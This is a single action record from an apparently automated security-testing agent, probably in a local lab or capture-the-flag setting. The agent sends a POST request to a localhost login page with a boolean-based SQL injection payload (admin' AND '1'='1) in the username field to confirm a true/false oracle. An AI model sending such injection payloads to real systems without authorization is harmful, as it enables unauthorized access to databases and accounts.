# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s; expect username field to produce different responses: 'password' when condition TRUE vs 'username' when condition FALSE","directly_call_identifier":"sqli_boolean_oracle_confirm_true_false","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"username=admin' AND '1'='1\u0026password=x\u0026submit=submit","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32812/index.php"},"next_movements":[{"content":"确认布尔oracle: admin' AND '1'='1 返回password(TRUE), admin' AND '1'='2 返回username(FALSE)","id":"sqli_true_baseline","op":"doing"}]}
```

